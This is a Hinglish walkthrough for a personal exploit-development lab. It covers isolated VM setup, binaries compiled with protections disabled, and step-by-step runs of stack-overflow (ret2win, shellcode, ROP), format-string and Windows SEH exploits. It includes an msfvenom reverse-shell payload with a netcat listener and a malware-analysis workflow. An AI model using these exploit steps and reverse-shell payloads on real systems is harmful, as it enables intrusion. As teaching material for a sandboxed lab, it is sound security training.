# RedLab - How to Run (Complete Walkthrough)

Ye file batati hai ki RedLab ke vulnerable programs aur exploits kaise
chalate hain - har step kyu chahiye, kya hoga, aur problems aaye toh
kya karna. Interview walkthrough ke liye bhi tyaar rehne ke liye.

> **WARNING:** Ye sab **isolated lab VM** me chalana hai - host machine
> pe kabhi nahi. Ye binaries deliberately broken hain (ASLR off, NX off,
> stack canaries off). Ek galat command tumhari host machine compromise
> kar sakti hai.

---

## Part 0 - Lab tyaar karo (one-time)

### 0.1 - VMware ya VirtualBox install

VMware Workstation Player (free): https://www.vmware.com/products/workstation-player.html

**Kyu:** Hypervisor chahiye taaki vulnerable systems aur live malware
host OS se completely separate rahe. Direct host pe kabhi mat chalao.

### 0.2 - Tin VMs banao

| VM | OS | Role | RAM |
|----|----|----|-----|
| `kali-attacker` | Kali Linux 2025.1 | Attacker (exploits chalane ke liye) | 4 GB |
| `ubuntu-target` | Ubuntu 18.04 x86 | Linux exploitation target | 2 GB |
| `win7-target` | Windows 7 SP1 x86 | Windows RE / SEH target | 2 GB |

**Kyu Win7 x86?**
- 32-bit (`x86`) chahiye kyunki saare classic exploit primitives 32-bit
  pe simple hain. 64-bit me `__chkstk`, register-based calling
  conventions, etc. distract karte hain - first principles nahi rehte.
- Win7 me default mitigations relaxed hain (DEP optional, ASLR partial)
  - 2025 ke production Windows pe ye exploits direct nahi chalenge

### 0.3 - Network configure karo

VMware me **Virtual Network Editor** open karo:
- Adapter `VMnet1` -> Host-only -> `192.168.56.0/24`
- DHCP enabled
- **Connect a host virtual adapter UNCHECK** (host machine isolation)

Har VM ki Settings > Network > "Host-only: VMnet1" select karo.

**Kyu:**
- Host-only matlab VMs sirf aapas me baat kar sakti hain, internet ya
  host machine se nahi
- Malware analysis ke time C2 callback internet pe nahi jayega
- Lab leak prevention - real-world incident response ka first principle

### 0.4 - Test karo network isolation

Kali se:
```bash
ping -c 1 192.168.56.20      # win7 target - SHOULD work
ping -c 1 192.168.56.30      # ubuntu target - SHOULD work
ping -c 1 8.8.8.8             # internet - MUST FAIL
```

**Agar 8.8.8.8 ping hota hai toh ruko** - NAT enabled hai aur lab leak
ho raha hai. VM Network Settings me wapas jao aur fix karo.

### 0.5 - Snapshots lo

Har VM boot karke first time setup hone ke baad:
- VMware menu > VM > Snapshot > Take Snapshot
- Name: `clean`
- Description: "First boot, no analysis run"

**Kyu:** Malware run karne ke baad VM corrupted hoti hai. Snapshot
revert karne se 10 sec me clean state mil jaata hai vs reinstall me 1 hour.

---

## Part 1 - Vulnerable binaries compile karo

### 1.1 - Linux targets (Ubuntu VM pe)

```bash
# Kali ya Ubuntu VM me file copy karo
scp -r vulns/ kali@192.168.56.10:/tmp/redlab/

# Ubuntu / Kali me
cd /tmp/redlab/vulns
sudo apt install gcc-multilib    # 32-bit headers
make linux
```

**Kya banega:**
- `stack_overflow` - 32-bit ELF, no protections
- `format_string` - 32-bit ELF, no protections

**Compile flags samjho (Makefile me):**
- `-m32` - 32-bit binary banao
- `-fno-stack-protector` - stack canary disable. Canary on hota toh
  overflow detect ho jata aur program abort kar deta
- `-z execstack` - stack ko executable banao. Default me NX (No-eXecute)
  ON hota hai jo shellcode execution rokta. Hum learning ke liye disable
- `-no-pie` - Position Independent Executable disable. PIE ON hota toh
  win() ka address har run me change hota (load-time ASLR like). Disable
  karne se address fixed rehta
- `-g` - debug symbols include karo. GDB me function names dikhenge
- `-O0` - no optimization. Compiler hamare buffer ko reorder na kare

### 1.2 - Windows target (Win7 VM pe)

```powershell
# Win7 VM me MinGW install (https://winlibs.com/)
# ya cross-compile Linux se:
cd /tmp/redlab/vulns
make windows                     # cross-compiles seh_overwrite.exe
scp seh_overwrite.exe Administrator@192.168.56.20:C:\redlab\
```

**Kya banega:** `seh_overwrite.exe` - 32-bit Windows PE without SafeSEH.

**`-Wl,--no-seh` ka matlab:** Linker ko bolo SafeSEH metadata mat
generate karo. SafeSEH ON hota toh OS exception dispatch ke time SEH
handler ki validity check karta - hamara fake handler reject ho jata.

### 1.3 - ASLR disable karo (Linux session-wide)

```bash
echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
```

**Kyu:** ASLR ON ke saath stack/heap/libc addresses har run me random
hote hain. exploit_bof.py me hardcoded `--win 0x080491D6` toh second run
me galat ho jata. Disable karke fixed addresses milte hain (learning ke
liye - real targets pe leak primitive find karke address chahiye).

**Re-enable karna mat bhulna** when done:
```bash
echo 2 | sudo tee /proc/sys/kernel/randomize_va_space
```

---

## Part 2 - Stack BOF exploit chalao (sabse pehle)

### 2.1 - Vulnerable binary explore karo

```bash
cd vulns
./stack_overflow AAAA
```

**Expected output:**
```
[*] win() at 0x080491d6
[*] You said: AAAA
[*] returned cleanly
```

**Note karo `win()` ka address** - hamesha same hoga (ASLR off + no-pie).

### 2.2 - Crash trigger karo

```bash
./stack_overflow $(python3 -c "print('A'*100)")
```

**Expected:** `Segmentation fault (core dumped)`. Buffer 64 bytes ka
hai, hum 100 bytes bhej rahe hain - saved EIP overwrite ho gaya `0x41414141`
(`AAAA`) se, jo invalid address hai, isliye segfault.

### 2.3 - Pattern se exact offset find karo (optional)

```bash
# pwntools install kar lo: pip install pwntools
python3 -c "from pwn import cyclic; print(cyclic(100).decode())"
# output: aaaabaaacaaadaaaeaa...

./stack_overflow aaaabaaacaaadaaaeaa...
# Segfault. dmesg | tail dekho EIP value:
# RIP: 0x6161616c (= "laaa" in cyclic pattern)

python3 -c "from pwn import cyclic_find; print(cyclic_find(0x6161616c))"
# output: 64 -> 64+4 = 68 bytes till saved EIP
```

**Kyu pattern:** Brute force se "100 try karo, 90, 70..." karne se
better hai. Pattern me har 4-byte sequence unique hota hai - jo bhi
overwrite hua, exact byte offset turant pata chal jaata hai.

### 2.4 - ret2win exploit chalao

```bash
python3 ../exploits/exploit_bof.py \
    --binary ./stack_overflow \
    --mode ret2win \
    --win 0x080491d6 \
    --launch
```

**Flags samjho:**
- `--binary` - vulnerable program ka path
- `--mode ret2win` - simplest mode. Saved EIP ko win() address se overwrite
- `--win 0x080491d6` - Step 2.1 me jo address note kiya tha
- `--launch` - actually program ko spawn kare. Bina iske sirf payload
  print karta hai (dry run)

**Kya hoga:**
```
[*] mode      : ret2win
[*] payload   : 72 bytes
[*] hex       : 41414141414141...d6910408
[*] launching ./stack_overflow
[*] You said: AAAAAAA...
[+] win() reached - control flow hijacked    <-- CONTROL HIJACKED
$                                            <-- shell spawned
```

**Magic kya hua:**
1. 64 byte 'A' (buffer fill)
2. 4 byte 'A' (saved EBP overwrite)
3. 4 byte `\xd6\x91\x04\x08` (saved EIP - little endian win() address)
4. Function returns - EIP pop hota hai - control win() pe jata hai

### 2.5 - Shellcode mode (advance)

```bash
# Pehle buffer ka stack address pata karo (GDB me)
gdb ./stack_overflow
(gdb) break vulnerable
(gdb) run AAAA
(gdb) x $esp
0xffffd520:    0x080491d6
# buffer roughly $esp + 16 hota hai = 0xffffd530

python3 ../exploits/exploit_bof.py --binary ./stack_overflow \
    --mode shellcode --buf 0xffffd530 --launch
```

**Kya hoga:** NOP sled + Aleph One shellcode + saved EIP ko buffer
address pe point kiya. Function return hote hi NOP sled run hota hai
(`\x90` = NOP), shellcode tak pahunch jaata hai, `execve("/bin/sh")`
fire hota hai → root shell.

**Important:** Shellcode mode ke liye NX OFF chahiye (-z execstack).
Modern systems pe NX ON hota hai isliye shellcode-on-stack chalega
nahi - ROP use karna padta hai.

### 2.6 - ROP mode (NX bypass)

```bash
# Step 1: libc base aur system() offset find karo
ldd ./stack_overflow | grep libc
# libc.so.6 => /lib32/libc.so.6 (0xf7d8a000)

readelf -s /lib32/libc.so.6 | grep -w system
#   1481: 00050da0  ... FUNC  WEAK  DEFAULT  13 system@@GLIBC_2.0

# system() = 0xf7d8a000 + 0x50da0 = 0xf7ddada0

# Step 2: "/bin/sh" string find karo
strings -a -t x /lib32/libc.so.6 | grep "/bin/sh"
# 1bba8f /bin/sh
# binsh_addr = 0xf7d8a000 + 0x1bba8f = 0xf7f45a8f

# Step 3: pop;ret gadget find karo
ROPgadget --binary ./stack_overflow --only "pop|ret"
# 0x080491be : pop edi ; ret

python3 ../exploits/exploit_bof.py --binary ./stack_overflow \
    --mode rop \
    --system 0xf7ddada0 \
    --binsh 0xf7f45a8f \
    --pop-ret 0x080491be \
    --launch
```

**Why this works even with NX:**
ROP koi naya code execute nahi karta - existing libc code ke chunks
("gadgets") ko chain karta hai. NX libc pages pe rakta hai naya code,
existing code chalane se nahi rok sakta.

---

## Part 3 - Format string exploit

### 3.1 - Read primitive

```bash
cd vulns
make format_string

# Stack offset find karo
./format_string "AAAA %p %p %p %p %p %p %p %p"
# AAAA 0xffffd520 0x10 0xf7e4d000 0x... 0x... 0x... 0x... 0x41414141

# 8th %p ne 0x41414141 print kiya - matlab humara input 8th arg pe hai
# offset = 8 (but exploit_fmt.py default 7 - depend karta hai libc version pe)
```

**Kya ho raha hai:** `printf(argv[1])` me argv[1] format string ban
gaya. Har `%p` ek stack slot read karta hai. Jab `0x41414141` (= "AAAA")
dikha, matlab humara controlled data wahaan hai - usi offset se write
primitive bhi work karega.

### 3.2 - Leak mode

```bash
python3 ../exploits/exploit_fmt.py \
    --binary ./format_string \
    --mode leak --offset 7 --launch
```

**Kya hoga:** Output me 16 stack words dikhenge separated by `|`.
Carefully dekho - libc addresses, return addresses, canaries (agar
canary on hota), aur "secret" string mil sakte hain.

### 3.3 - Write mode (target redirect)

```bash
# format_string output me se note karo:
# [*] target @ 0x0804c034
# [*] win    @ 0x08049246

python3 ../exploits/exploit_fmt.py --binary ./format_string \
    --mode write --offset 7 \
    --target-addr 0x0804c034 \
    --win 0x08049246 \
    --launch
```

**Magic:**
1. Payload ke shuru me 4 addresses likhe hain: `&target+0`, `+1`, `+2`, `+3`
2. Phir `%hhn` directives `target` pointer ke 4 bytes ko byte-by-byte
   overwrite karte hain
3. `%hhn` "abhi tak kitne bytes print hue" wo 1 byte ke roop me likhta
   hai diye gaye address pe
4. `%xc` se intentionally x bytes print karke counter manipulate karte hain
5. Result: `target` ab `win()` pe point karta hai → main() me `target()`
   call hua → win() execute → shell

---

## Part 4 - SEH overwrite exploit (Win7 lab)

### 4.1 - Pattern se offset find karo (Immunity Debugger)

```powershell
# Win7 me Immunity Debugger open karo, seh_overwrite.exe attach
# mona.py loaded hona chahiye

!mona pattern_create 500
# 500-byte cyclic pattern .py me copy karo

python exploit_seh.py --offset 500 --gadget 0x41414141 \
    --shellcode calc --launch
# Crash hoga, Immunity me SEH chain dekho - "Aa1Aa2..." pattern dikhega

!mona pattern_offset Aa3A
# output: 256 -> next-SEH offset 256 hai
```

### 4.2 - POP POP RET gadget find karo

```powershell
!mona seh -m seh_overwrite.exe
# OR scan modules without SafeSEH:
!mona modules
# Find DLL where SafeSEH=False, ASLR=False, RebaseFalse
# Note address of POP POP RET, e.g. 0x10015a3b
```

**Kyu POP POP RET:** Exception fire hone par stack layout aisa hota
hai ki SEH-handler-pointer call hone se 2 stack values pop karni padti
hain return-into-shellcode reach karne ke liye. POP POP RET wahi karta hai.

### 4.3 - Shellcode generate karo

```bash
# Kali pe
msfvenom -p windows/exec CMD=calc.exe \
         -b "\x00\x0a\x0d" \
         -f python -v shellcode \
         > calc_sc.py

# ya reverse shell ke liye:
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.56.10 LPORT=4444 \
         -b "\x00\x0a\x0d" -f raw -o stage2.bin

# Kali pe listener start
nc -lvnp 4444
```

**`-b "\x00\x0a\x0d"` kyu:** Bad chars - jo bytes shellcode me hone se
strcpy / file read break ho jaata hai:
- `\x00` - null terminator (strcpy stop)
- `\x0a` - line feed
- `\x0d` - carriage return

### 4.4 - Final exploit chalao

```powershell
python exploit_seh.py \
    --offset 256 \
    --gadget 0x10015a3b \
    --shellcode raw --raw stage2.bin \
    --launch
```

**Sequence jo execute hoti hai:**
1. 256 bytes 'A' fill stack buffer
2. 4 bytes `\xeb\x06\x90\x90` (next-SEH = short JMP +6)
3. 4 bytes `\x3b\x5a\x01\x10` (SEH handler = POP POP RET gadget)
4. NOP sled + shellcode
5. Buffer overflow trigger karta hai exception
6. OS SEH dispatcher invoke karta hai → POP POP RET pe land
7. POP POP cleans 2 stack values, RET → next-SEH (short jmp)
8. JMP +6 lands in NOP sled → slides to shellcode → calc.exe / shell

---

## Part 5 - Malware analysis workflow

### 5.1 - Sample lao (CAREFUL)

```bash
# Win7 VM me, host-only network detached:
# MalwareBazaar, theZoo, Kaggle malware datasets - educational corpus only

# ZIP password "infected" se protect hota hai
unzip -P infected sample.zip
```

**Kyu password:** Host AV (Windows Defender) ZIP scan karke detect kar
leta hai aur quarantine kar deta. Password protection se inside content
visible nahi hota AV ko - ZIP intact rehta hai analyst ke liye.

### 5.2 - Triage commands

```powershell
# In Win7 RE VM:
certutil -hashfile sample.exe SHA256
# SHA-256 note karo

CFF_Explorer.exe sample.exe
# - Sections list (entropy >7 = packed?)
# - Imports tab (WININET? CRYPT32? -> network/encryption hints)
# - Resources (icons can hint at fake legit-app)

floss.exe sample.exe > strings.txt
# FLOSS extracts both regular AND stack-strings
```

### 5.3 - Static analysis (Ghidra)

```
1. Ghidra start, new project
2. File > Import > sample.exe
3. Auto-analyze (default options)
4. Symbol Tree > Functions > entry
5. Decompile (right pane)
6. Cross-references walk karo dangerous APIs ke:
   - VirtualAlloc + PAGE_EXECUTE_READWRITE -> loader pattern
   - WriteProcessMemory + CreateRemoteThread -> injection
   - RegSetValueExA + Run key -> persistence
   - InternetOpenA / WSASend -> C2
```

Reference: `analysis/sample1_writeup.md` aur `sample2_writeup.md` me
detailed walkthrough hai.

### 5.4 - Dynamic analysis (x64dbg + ProcMon)

```
1. ProcMon start karo, filter: "Process Name is sample.exe"
2. Wireshark start karo, capture host-only adapter pe
3. x64dbg me sample.exe load karo
4. Breakpoints lagao:
   - bp VirtualAlloc
   - bp InternetOpenA
   - bp CreateProcessA
5. Run (F9). Har breakpoint pe:
   - Stack arguments dekho (kya parameter pass hua)
   - Registers, esp arguments tab
   - Step over / into to follow flow
6. ProcMon me file/registry events dekho
7. Wireshark me network IOCs capture hue
```

### 5.5 - VM revert (CRITICAL)

```
Analysis ke baad ALWAYS:
VM > Snapshot > Revert to: clean
```

**Kyu:** Sample run hone ke baad VM compromised hai. Even if "behaviour
captured" lagta ho, persistence mechanisms (registry run keys, services,
WMI subscriptions) baaki hain. Revert se 100% clean state.

---

## Part 6 - Interview demo script (90 seconds)

```
"Yahan tin alag exploit primitives ka end-to-end PoC hai."

1. cd vulns; make linux           [10 sec]
   "Compile flags dekho - canary off, NX off, no-pie, m32"

2. ./stack_overflow AAAA           [5 sec]
   "Banner me win() ka address dikha raha hai"

3. python3 ../exploits/exploit_bof.py \
      --mode ret2win --win 0x080491d6 --launch    [10 sec]
   "Saved EIP overwrite, win() reached"

4. cat ../exploits/exploit_bof.py | head 30      [10 sec]
   "p32 little-endian pack, 64+4 padding, mode flag"

5. cat ../analysis/sample1_writeup.md | head 50  [15 sec]
   "Triage to ATT&CK mapping - same template har sample pe"

6. cat ../attack_chain.md          [10 sec]
   "Aggregated MITRE ATT&CK across all artefacts"

7. cat ../lab_setup.md | head 30   [15 sec]
   "OPSEC - host-only network, NAT off, snapshot revert protocol"

8. Q&A ready                        [15 sec]
   "Common questions: SafeSEH bypass? - SEHOP / non-SafeSEH module gadget"
   "Modern Win10 mitigations? - CFG, ACG - need separate primitives"
```

---

## Part 7 - Common errors aur fixes

| Error | Reason | Fix |
|-------|--------|-----|
| `Segmentation fault` (when running exploit) | Address galat / ASLR on | `cat /proc/sys/kernel/randomize_va_space` -> 0 confirm karo |
| `gcc: error: unrecognized command line option '-m32'` | 32-bit support nahi hai | `sudo apt install gcc-multilib libc6-dev-i386` |
| `nc: command not found` (Windows) | netcat absent | Use `ncat` (comes with Nmap) ya `Test-NetConnection` |
| `Mona is not loaded` (Immunity) | mona.py missing | Download mona.py to `C:\Program Files\Immunity Inc\Immunity Debugger\PyCommands\` |
| Shellcode runs but no shell | Bad chars in payload | `msfvenom -b "\x00\x0a\x0d\x20"` add more bad chars |
| Win7 boot loop after malware | VM corrupted | Snapshot revert (yahi snapshots ke liye hote hain) |
| ASLR re-enable kaise karu | Permanent kaise rahe? | `echo 2 | sudo tee /proc/sys/kernel/randomize_va_space` (default value) |

---

## Summary

```
Setup           : 3 VMs, host-only net, snapshots, NAT off
Compile vulns   : make linux  /  make windows  (in vulns/)
ASLR off        : echo 0 > /proc/sys/kernel/randomize_va_space
BOF basic       : exploit_bof.py --mode ret2win --launch
BOF + NX bypass : exploit_bof.py --mode rop --system X --binsh Y --pop-ret Z
Format string   : exploit_fmt.py --mode write --target-addr X --win Y
SEH overwrite   : exploit_seh.py --offset X --gadget Y --shellcode raw
Malware         : Win7 RE VM + Ghidra + x64dbg + ProcMon + Wireshark + REVERT
```

> "If you cannot reproduce it from snapshot, you do not understand it."
> - probably someone wise on the OffSec forums
